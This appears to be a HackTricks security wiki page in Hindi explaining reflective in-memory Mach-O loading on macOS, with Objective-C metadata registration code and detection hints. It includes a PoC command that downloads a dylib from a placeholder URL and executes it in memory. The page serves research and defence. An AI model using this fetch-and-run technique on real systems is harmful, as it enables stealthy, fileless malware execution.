# <span class="translation-source-anchor" id="reflective-mach-o-loading-on-macos"></span>macOS पर रिफ्लेक्टिव Mach-O लोडिंग

{{#include ../../../banners/hacktricks-training.md}}

रिफ्लेक्टिव लोडर अपने ही प्रोसेस में पहले से मौजूद बाइट्स से Mach-O इमेज मैप करता है, फिर पेलोड फ़ाइल खोलने के लिए सिस्टम लोडर से कहे बिना उसे लिंक करके उसके इनिशियलाइज़र चलाता है। यह **प्रोसेस के भीतर कोड निष्पादन** है, न कि विशेषाधिकार बढ़ाने या दूरस्थ प्रोसेस में इंजेक्शन करने की कोई विधि।<sup>[[2]](#references)</sup>

हाल के macOS संस्करणों में, पुराना `NSCreateObjectFileImageFromMemory`/`NSLinkModule` तरीका इमेज को डिस्क पर लिखता है। इसके बजाय ReflectiveLoader, Apple dyld का पुराना लोडिंग कोड एम्बेड करता है; Wardle ने macOS 15 और 26 पर इसका प्रदर्शन किया।<sup>[[2]](#references)[[3]](#references)</sup>

अगर लोडर Hardened Runtime का उपयोग करता है, तो उसकी बिना हस्ताक्षर वाली इन-मेमरी कोड को एक्ज़ीक्यूटेबल-मेमोरी अपवाद की ज़रूरत होती है, जैसे `com.apple.security.cs.allow-unsigned-executable-memory` या `com.apple.security.cs.disable-executable-page-protection`; अन्यथा कोड-साइनिंग प्रवर्तन निष्पादन को रोक देता है। यह लोडर के हस्ताक्षर की पाबंदी है, विशेषाधिकार बढ़ाने का कोई तरीका नहीं। [macOS एंटाइटलमेंट संदर्भ](../macos-security-protections/macos-dangerous-entitlements.md#comapplesecuritycsallow-unsigned-executable-memory) देखें।<sup>[[2]](#references)</sup>

PoC के लिए ऐसा URL दें जो कच्चा Mach-O **बंडल, फ़्रेमवर्क या dylib** सर्व करे। इसकी `main.mm` खाली डाउनलोड अस्वीकार करती है और बताती है कि `LC_DYLD_CHAINED_FIXUPS` का उपयोग करने वाले पेलोड समर्थित नहीं हैं। स्थानीय पाथनेम भी स्वीकार किया जाता है, लेकिन यह इनपुट फ़ाइल-रहित वर्कफ़्लो नहीं है। URL वाला रूप बाइट्स को `NSData` में पढ़ता है और उसका बफ़र तथा लंबाई `custom_dlopen_from_memory` को देता है।<sup>[[4]](#references)</sup>

```bash
./PoC 'https://example.invalid/payload.dylib'
```

एम्बेड किया गया लोडर `ImageLoaderMachO::instantiateFromMemory` को कॉल करता है, फिर `image->link`। यह Objective-C मेटाडेटा को लिंक करने के **बाद, लेकिन उससे पहले** पंजीकृत करता है`image->runInitializers`, जो कंस्ट्रक्टर चलाता है।<sup>[[5]](#references)</sup> पंजीकरण के बिना, Objective-C संदेश भेजने वाला कंस्ट्रक्टर `unrecognized selector sent to instance` त्रुटि के साथ विफल हो सकता है।<sup>[[3]](#references)</sup> [dyld की सामान्य इमेज-लोडिंग प्रक्रिया](macos-library-injection/macos-dyld-process.md#flow) देखें और [Mach-O सेक्शन संदर्भ](../macos-files-folders-and-binaries/universal-binaries-and-mach-o-format.md#objective-c-common-sections) भी।

## <span class="translation-source-anchor" id="activating-objective-c-metadata"></span>Objective-C मेटाडेटा सक्रिय करना

सामान्य dyld लोडिंग से अलग, पुराने इमेज लोडर को एम्बेड करने से पेलोड का Objective-C मेटाडेटा अपने-आप `libobjc` के लिए उपयोग योग्य नहीं बनता।<sup>[[3]](#references)</sup> LLVM JIT के अनुकूलित तरीके में मैप किए गए `__DATA` और `__DATA_CONST` Objective-C सेक्शन को स्कैन किया जाता है, फिर कंस्ट्रक्टर चलने से पहले ये चरण पूरे किए जाते हैं:<sup>[[1]](#references)[[5]](#references)[[6]](#references)</sup>

1. `__objc_selrefs` में `sizeof(SEL)` के अंतराल से आगे बढ़ते हुए देखें। प्रत्येक गैर-शून्य सिलेक्टर का नाम `sel_getName` से प्राप्त करें, उसे `sel_registerName` में दें, और सेक्शन के पॉइंटर को कैनोनिकल `SEL` से बदलें।
2. `__objc_classlist` से क्लासें इकट्ठा करें और सुपरक्लास निर्भरताएँ पहले हल करते हुए उन्हें `objc_readClassPair` से पंजीकृत करें।
3. `__objc_classrefs` और `__objc_superrefs` के संदर्भों को पंजीकृत क्लासों या मेटाक्लासों से बदलें, और `__objc_catlist` से कैटेगरी मेथड जोड़ें।

उदाहरण के लिए, `ObjCRuntime.cpp` में सिलेक्टर की मरम्मत इसके बराबर है:<sup>[[6]](#references)</sup>

```objectivec
for (uint8_t *cursor = sectionStart;
     cursor < sectionStart + selRefsSectionSize;
     cursor += sizeof(SEL)) {
    SEL *selector = (SEL *)cursor;
    if (*selector == NULL) continue;
    *selector = sel_registerName(sel_getName(*selector));
}
```

यह PoC आंतरिक Objective-C रनटाइम व्यवहार पर निर्भर करता है और Mach-O फ़ॉर्मैट की हर सुविधा का समर्थन नहीं करता, इसलिए इसका पंजीकरण कोड किसी सामान्य, सीधे इस्तेमाल किए जा सकने वाले लोडर के बजाय कार्यान्वयन का संदर्भ है।<sup>[[1]](#references)[[4]](#references)[[6]](#references)</sup> पंजीकरण, संदर्भित Apple क्लासों और मेथडों के लिए भी ज़रूरी है और पेलोड द्वारा परिभाषित क्लासों के लिए भी।<sup>[[3]](#references)</sup>

लेखक के परीक्षणों में रिफ्लेक्टिव रूप से लोड की गई इमेज `dyld_all_image_infos` में दिखाई नहीं देती। इसके बजाय, इसकी अनाम निष्पादन योग्य मैपिंग `dylib` के बिना नाम वाले क्षेत्रों के रूप में `vmmap` में दिखाई दे सकती हैं; नमूने लिए गए फ़्रेम `<unknown binary>` के रूप में दिखाए जा सकते हैं। ये निरीक्षण के संकेत हैं, इस लोडर से विश्वसनीय रूप से जोड़ने का आधार नहीं, और किसी अन्य प्रक्रिया की टास्क जानकारी तक पहुँच एंटाइटलमेंट से सीमित होती है। प्रक्रिया-पहुँच संबंधी सीमाओं के लिए [macOS मेमोरी डंपिंग](../macos-files-folders-and-binaries/macos-memory-dumping.md) देखें।<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [macOS पर LLVM JIT, Objective-C और Swift: ज्ञान का संकलन](https://stanislaw.github.io/2018-09-03-llvm-jit-objc-and-swift-knowledge-dump.html)
- [2] [macOS पर रिफ्लेक्टिव कोड लोडिंग बहाल करना (भाग I)](https://objective-see.org/blog/blog_0x7C.html)
- [3] [macOS पर रिफ्लेक्टिव कोड लोडिंग बहाल करना (भाग II)](https://objective-see.org/blog/blog_0x82.html)
- [4] [ReflectiveLoader PoC main.mm](https://github.com/pwardle/ReflectiveLoader/blob/main/PoC/PoC/main.mm)
- [5] [ReflectiveLoader custom_dlfcn.cpp](https://github.com/pwardle/ReflectiveLoader/blob/main/loader/src/custom_dlfcn.cpp)
- [6] [ReflectiveLoader ObjCRuntime.cpp](https://github.com/pwardle/ReflectiveLoader/blob/main/loader/src/ObjCRuntime.cpp)
